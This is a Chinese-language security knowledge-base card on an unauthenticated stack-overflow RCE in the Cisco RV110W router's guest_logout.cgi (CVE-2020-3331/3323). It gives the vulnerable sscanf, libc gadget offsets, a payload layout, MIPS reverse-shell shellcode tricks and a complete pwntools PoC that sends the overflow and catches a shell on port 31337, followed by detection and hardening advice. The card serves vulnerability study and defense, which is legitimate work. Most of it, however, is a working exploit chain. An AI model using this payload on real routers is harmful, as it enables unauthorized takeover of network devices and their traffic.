---
id: iot-cisco-rv110w-guest-logout-cgi-sscanf-stack-overflow-rce
title: 思科 RV110W guest_logout.cgi 的 sscanf %[^;] 栈溢出：覆盖保存的 s0/ra 借 libc 两段跳板落到栈上执行 MIPS 反弹 shell（未认证 RCE）
type: scenario
domain: iot
path: iot
technique: cisco-rv110w-guest-logout-cgi-sscanf-mips-stack-overflow-shellcode
tags:
- iot
- router
- cisco
- httpd
- cgi
- mips
- stack-overflow
- sscanf
- shellcode
- rce
- firmware
cve:
- CVE-2020-3331
- CVE-2020-3323
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V933
  verified_at: '2026-11-17T22:55:29+08:00'
  notes: 已完整重读 content.md 与全部 6 张图：图01 VulFocus 靶场卡（libc base 0x776f6000，与原文 PoC 0x77a6a000 属不同环境，卡内未混用）、图02-04 buildroot 配置、图05 反弹 shell uname -a 回显、图06 Docker/QEMU 架构图。逐项核对：sscanf(v11,"%[^;];%*[^=]=%[^\n]",v29,v28) 与 0x40 memset、VERIFY_MAC_17/VERIFY_IPv4/strstr 前置校验、尾声 lw s0,0xc0($sp)..jr $ra、跳板偏移 libc+0x3D050(xdr_free+16)/0x257A0(fclose+304)、payload 结构 19+49 填充与吞指令/空字节坑，均与原文及截图一致；dedup 仅自身 exact，其余候选（MIPS ret2shellcode、Vivotek ARM ROP、RV34x 命令注入）非同链，dedup_review 成立；dup-scan.json 无本篇 pair；原文未给受影响版本、非组件类，未设 versions。修正：原文反弹 shell 图片提示符为 $、未演示 id/账户，已将标题及正文三处"root 权限"改为"httpd 进程权限（真实固件通常为 root，原文未显式演示账户）"。未验证点：PoC 未在本机复跑；原文 qemu 参数拼写作 nokalsr（卡内保留正确写法 nokaslr 的语义表述）。
url: /docs/iot/iot-cisco-rv110w-guest-logout-cgi-sscanf-stack-overflow-rce/
draft: false
kb_aliases:
- 思科 RV110W 栈溢出
- guest_logout.cgi sscanf 溢出
- CVE-2020-3331
- CVE-2020-3323
- RV110W 未认证 RCE
- MIPS ret2stack shellcode
---

## 一句话结论

思科 RV110W 的 httpd 在处理 `/guest_logout.cgi` 时，把参数 `submit_button` 用无宽度限制的 `sscanf(v11, "%[^;];%*[^=]=%[^\n]", v29, v28)` 解析进 0x40 字节栈缓冲区 `v29`；攻击者只需让 `cmac` 是合法 MAC、`cip` 是合法 IPv4、`submit_button` 以 `status_guestnet.asp` 开头，即可在未认证情况下溢出栈上保存的 `s0` 与 `ra`：把 `ra` 指向 libc 中 `addiu $a0,$sp,0x18; jalr $s0`，把 `s0` 指向 libc 中 `move $t9,$a0; jalr $a0`，函数返回后 `a0` 恰好指向缓冲区内放置的 MIPS shellcode，最终以 httpd 进程的权限拿到反弹 shell（真实固件上 httpd 通常以 root 运行；原文未显式演示账户）。

## 原理

- **入口与前置校验**：`guest_logout.cgi` 从请求取 `cmac`、`cip`、`submit_button` 三个参数；只有 `VERIFY_MAC_17(cmac)`（MAC 格式）与 `VERIFY_IPv4(cip)`（IPv4 格式）都通过，且 `strstr(submit_button, "status_guestnet.asp")` 命中时，才走到漏洞点。这三个条件都易于满足，接口未要求认证。
- **溢出点**：`memset(v29, 0, 0x40); memset(v28, 0, sizeof(v28));` 之后执行 `sscanf(v11, "%[^;];%*[^=]=%[^\n]", v29, v28)`。`%[^;]` 表示"读取分号前所有字符"，没有写最大宽度（如 `%63[^;]`），因此只要 `submit_button` 中不含分号，整串内容都会写进 0x40 字节的 `v29`，越过缓冲区覆盖相邻栈变量与保存的寄存器。`%*[^=]` 的 `*` 只是抑制赋值，`=%[^\n]` 继续写 `v28`（第二个落点，可继续控制）。
- **栈布局与控制点**：进入函数尾声时汇编为 `lw s3,0xcc($sp); lw s2,0xc8($sp); lw s1,0xc4($sp); lw s0,0xc0($sp); move v0,zero; jr $ra`——即从栈上恢复 `s0` 等寄存器后按 `ra` 返回。溢出让攻击者直接控制保存的 `s0` 和 `ra` 两个槽位。原文通过 cyclic 找到 `ra` 偏移，`s0` 偏移则手工调试确定（说明不同固件版本栈帧/局部变量布局可能不同，需按目标二进制重新核对）。
- **两段 libc 跳板**（地址为 libc 基址 + 偏移，原文环境 libc 基址 0x77a6a000）：
  1. `ra` 覆盖为 libc+0x257A0（`fclose+304`）：`addiu $a0, $sp, 0x18` 后 `move $t9, $s0; jalr $t9`——把 `a0` 设置成栈上 `ra` 槽之后 0x18 字节处，即 shellcode 起始地址（该处由溢出写入）。
  2. `s0` 覆盖为 libc+0x3D050（`xdr_free+16`）：`move $t9, $a0; jalr $t9`（`jalr $a0`）——跳转到上一步算好的 `a0`。
  于是执行流为：`jr $ra` → 跳板 1 设置 `a0=sp+0x18` 并跳 `s0` → 跳板 2 跳 `a0` → 执行栈上 shellcode。全程不需要知道绝对栈地址，只需知道 libc 基址；真实设备无 ASLR（原文 QEMU 也以 `nokaslr` 关闭 ASLR 对齐设备），libc 基址固定可预先获取。
- **shellcode**：MIPS little-endian Linux 反弹 shell（经典 200 字节版本，pwntools `context(arch='mips', endian='little', os='linux')` 汇编后拼入；原文按目标改写回连地址）。两个实测坑：(1) 栈上 shellcode 第一条指令会被"吞掉"，所以把首条 `slti $a0,$zero,0xFFFF` 重复写一条，让真正的第一条完整执行；(2) CGI 参数在 `\x00` 处截断，shellcode 必须无空字节——msf 默认生成的版本含 0x00 不可用。
- **为什么成立**：嵌入式 httpd 通常以 root 运行、栈可执行且 ASLR 缺失是这类老固件的常态；`sscanf` 的字符集转换没有宽度上限是 C 标准语义（`%[...]` 默认无界），字符来源完全可控，溢出到返回地址的路径上只有可满足的格式校验。

## 触发条件

- 目标为思科 RV110W（文章标题同时标注 CVE-2020-3331 与 CVE-2020-3323；正文只分析 `guest_logout.cgi` 这一处 sscanf 溢出，未逐条对应 CVE），`/guest_logout.cgi`（或等价 httpd 路由）可达且未要求认证。
- 目标 httpd 为 MIPS little-endian、无 ASLR（或已泄漏 libc 基址）、栈可执行；libc 中存在 `move $t9,$a0; jalr $a0` 与 `addiu $a0,$sp,0x18; ... jalr $s0` 两个跳板（偏移随 libc 版本核对）。
- 能发送 POST 参数 `cmac`、`cip`、`submit_button`；`cmac` 满足 MAC 格式、`cip` 满足 IPv4 格式，`submit_button` 以 `status_guestnet.asp` 开头且不含分号（保证 `%[^;]` 全量拷贝）。
- 设备可从攻击者主机回连（反弹 shell 需要出网/路由可达）。

## 利用步骤

1. 确认目标 Web 管理接口可达，请求 `/guest_logout.cgi` 观察响应；在固件/模拟环境中用 IDA 定位 `guest_logout_cgi` 中 `sscanf(v11, "%[^;];%*[^=]=%[^\n]", v29, v28)` 与函数尾声 `lw s0,0xc0($sp); ... jr $ra`。
2. 确定 libc 基址与两个跳板偏移：`move $t9,$a0; jalr $a0`（原文 libc+0x3D050）与 `addiu $a0,$sp,0x18; move $t9,$s0; jalr $t9`（原文 libc+0x257A0）；可用 GDB 在 httpd 中调试确认。
3. 调试确定 `v29` 到保存 `s0`、`ra` 的偏移：payload 前缀 = `status_guestnet.asp` + 填充到 s0 槽 → `p32(jmp_a0)` → 0x20 字节填充 → `p32(jmp_s0)` → 0x18 字节填充 → shellcode（原文偏移为 19+49 字节后放 s0）。
4. 用 pwntools 汇编无空字节的 MIPS 反弹 shell（首条指令重复一遍绕"吞指令"），回连 IP/端口按目标修改。
5. 发送 `POST /guest_logout.cgi`，参数 `cmac` 填合法 MAC（如 `7a:29:9f:d3:d2:6e`）、`cip` 填合法 IPv4、`submit_button` 填上述二进制 payload；本机监听回连端口，收到 shell 即完成 RCE（权限取决于 httpd 运行账户，真实固件通常为 root）。
6. 本地复现可参照原文的 QEMU 环境：mipsel malta Debian wheezy + 固件 squashfs-root `chroot`，用 buildroot 交叉编译 `nvram.so` 伪造 `nvram_get("lan_ipaddr")` 等返回值，`LD_PRELOAD=./nvram.so ./httpd` 启动（该环境搭建方式与既有固件仿真卡重叠，见关联）。

## PoC

```python
# 原文 PoC 核心（MIPS little-endian；地址随固件/libc 版本变化）
from pwn import *
import thread, requests
context(arch='mips', endian='little', os='linux')
io     = listen(31337)
libc   = 0x77a6a000
jmp_a0 = libc + 0x0003D050  # move $t9,$a0 ; jalr $a0
jmp_s0 = libc + 0x000257A0  # addiu $a0,$sp,0x18 ; move $t9,$s0 ; jalr $t9

shellcode = asm(open('reverse_shell_mips.asm').read())   # 无 \x00，首条指令重复一次
payload = "status_guestnet.asp" + 'a'*49 + p32(jmp_a0) + 0x20*'a' + p32(jmp_s0) + 0x18*'a' + shellcode
paramsPost = {
    "cmac": "7a:29:9f:d3:d2:6e",       # 过 VERIFY_MAC_17
    "submit_button": payload,          # 过 strstr("status_guestnet.asp") 并触发 sscanf 溢出
    "cip": "192.168.1.1",              # 过 VERIFY_IPv4
}

def attack():
    try:
        requests.post("http://10.10.10.3/guest_logout.cgi", data=paramsPost, verify=False)
    except Exception:
        pass

thread.start_new_thread(attack, ())
io.wait_for_connection()
log.success("getshell")
io.interactive()
```

```c
// 漏洞点（原文 IDA 伪代码）
v10 = get_cgi("cip");
v11 = get_cgi("submit_button");
v5  = get_cgi("cmac");
if (v5 && v10) {
    memset(v29, 0, 0x40u);
    memset(v28, 0, sizeof(v28));
    if (VERIFY_MAC_17(v5) && VERIFY_IPv4(v10)) {
        if (!strstr(v11, "status_guestnet.asp")) goto LABEL_31;
        sscanf(v11, "%[^;];%*[^=]=%[^\n]", v29, v28);   // %[^;] 无宽度限制 -> 溢出 v29
    }
}
```

## 变体与关联

- 同类格式串溢出：`sscanf`/`scanf` 的 `%[`、`%s` 无宽度限制在嵌入式 CGI 中很常见；若 httpd 同时把参数写 `v28`（`=%[^\n]`），第二段也能作为第二级溢出/数据落点。
- 环境搭建（本文仿真部分）：QEMU malta + Debian wheezy/squeeze mipsel + 固件 rootfs chroot + `nvram_get` 的 `LD_PRELOAD` 伪造，与 [[code-analysis-reverse-firmware-qemu-system-mipsel-router-httpd]]、[[code-analysis-reverse-firmware-qemu-user-mips-ldpreload-gdb]] 覆盖的仿真方式重叠，不另立卡。
- 同厂商路由器 Web 接口漏洞：[[iot-cisco-rv34x-upload-cgi-fileparam-command-injection-cve-2020-3451]]、[[iot-cisco-rv34x-unauth-upload-cgi-mv-login-xss]]（不同型号/不同缺陷类型）。
- MIPS 栈溢出利用基础见 [[binary-pwn-stack-mips-hedwig-cgi-uid-rop]]（同类 MIPS CGI 栈溢出，用 ROP 而非栈上 shellcode）。
- 边界：目标固件启用 ASLR/栈不可执行、libc 版本不同导致跳板偏移变化、`guest_logout.cgi` 被关闭或加鉴权、httpd 非 root 运行时链不成立或危害降级。

## 检测与防御

- **修复**：升级到厂商修复固件（RV110W 已 EOL，建议更换设备）；确认 `sscanf` 的字符集转换带宽度限制并在解析前对 `submit_button` 做长度上限校验。
- **加固**：管理接口不要暴露在 WAN 侧；关闭未使用的 CGI；httpd 以最小权限运行；固件启用 ASLR/栈保护并移除栈可执行。
- **检测**：请求 `/guest_logout.cgi` 的 `submit_button` 含 `status_guestnet.asp` 后跟大量非分号字节（尤其 `\x77` 等地址字节）或超长二进制；进程崩溃/重启日志；设备出现异常出网连接与 31337 等监听端口；HTTP 日志中 curl/pwntools 特征 User-Agent。
